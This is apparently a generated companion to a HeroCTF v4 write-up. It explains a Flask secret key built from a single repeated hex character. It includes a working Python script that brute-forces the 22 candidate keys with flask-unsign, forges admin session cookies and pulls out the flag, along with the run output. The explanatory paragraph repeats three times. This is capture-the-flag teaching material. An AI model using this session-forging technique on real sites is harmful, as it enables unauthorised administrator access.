# SmallMistakeBigMistake

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2B6413E8353B6EFF`
> Repository: HeroCTF/HeroCTF_v4
> Original path: Web/SmallMistakeBigMistake/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Web/SmallMistakeBigMistake/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** HeroCTF V 4
**Difficulty:** 

## Description

The website developer made a small mistake in the code of his website. Can you identify and exploit it to extract the flag? URL : http://xxx Format : <REDACTED_FLAG> Auteur : xanhacks

## Concept

The website developer made a small mistake in the code of his website. Can you identify and exploit it to extract the flag? URL : http://xxx Format : <REDACTED_FLAG> Auteur : xanhacks

## Objective

Reproduce the documented solution for SmallMistakeBigMistake and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up
- Write Up (command 2)
- Write Up (command 3)

## Tools

python

## Phases

### analysis: Write Up

The Flask secret is generated using the following line of code : app.secret_key = choice(hexdigits) * 32 However, this line will generate a random character multiplied by 32 and not 32 random characters as you might think. Example : By knowing the Flask secret, you can create your own session cookie and thus get past the administrator. Just brute force the 22 (len(hexdigits)) possibilities. You can do it with a simple python script : Execution :

```python
>>> from random import choice
>>> from string import hexdigits
>>>
>>> hexdigits
'0123456789abcdefABCDEF'
>>> len(hexdigits)
22
>>> choice(hexdigits)
'1'
>>> choice(hexdigits)
'8'
>>> choice(hexdigits)
'b'
>>> # All characters are the same
>>> choice(hexdigits) * 32
'99999999999999999999999999999999'
>>> choice(hexdigits) * 32
'cccccccccccccccccccccccccccccccc'
>>> choice(hexdigits) * 32
'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb'
>>> # Example of 32 random characters
>>> "".join([choice(hexdigits) for _ in range(32)])
'98429d37F096cB6b5EB4bdD0D24d0DB9'
>>> "".join([choice(hexdigits) for _ in range(32)])
'7722Fdb6FaCeBbc10af8e3ca1894EBFe'
>>> "".join([choice(hexdigits) for _ in range(32)])
'89EEE9ef54eC78BF13bcC320Fa2b0Dab'
```

### analysis: Write Up (command 2)

The Flask secret is generated using the following line of code : app.secret_key = choice(hexdigits) * 32 However, this line will generate a random character multiplied by 32 and not 32 random characters as you might think. Example : By knowing the Flask secret, you can create your own session cookie and thus get past the administrator. Just brute force the 22 (len(hexdigits)) possibilities. You can do it with a simple python script : Execution :

```python
#!/usr/bin/env python3
from string import hexdigits

# python3 -m pip install requests flask-unsign
from requests import get
from flask_unsign import session, DEFAULT_SALT

for c in hexdigits:
    secret = c * 32
    session_cookie = session.sign(
        value={"username": "admin"}, secret=<REDACTED_SECRET>, salt=DEFAULT_SALT, legacy=False
    )

    cookies = {"session": session_cookie}
    print("Trying with '" + c + "' ...")
    req = get("http://127.0.0.1:5000/", cookies=cookies)

    if not "You are not admin !" in req.text:
        print("Flag :", req.text.split("")[1].split("")[0])
        break
```

### analysis: Write Up (command 3)

The Flask secret is generated using the following line of code : app.secret_key = choice(hexdigits) * 32 However, this line will generate a random character multiplied by 32 and not 32 random characters as you might think. Example : By knowing the Flask secret, you can create your own session cookie and thus get past the administrator. Just brute force the 22 (len(hexdigits)) possibilities. You can do it with a simple python script : Execution :

```bash
python3 solve.py
Trying with '0' ...
Trying with '1' ...
Trying with '2' ...
Trying with '3' ...
Trying with '4' ...
Trying with '5' ...
Trying with '6' ...
Trying with '7' ...
Trying with '8' ...
Trying with '9' ...
Trying with 'a' ...
Flag : <REDACTED_FLAG>
```

## Source

- Repository: `HeroCTF/HeroCTF_v4`
- Path: `Web/SmallMistakeBigMistake/README.md`
- Commit: `33057ed37e9c119c4ac9f949c9c14c451e46af4c`
- URL: https://github.com/HeroCTF/HeroCTF_v4/blob/33057ed37e9c119c4ac9f949c9c14c451e46af4c/Web/SmallMistakeBigMistake/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
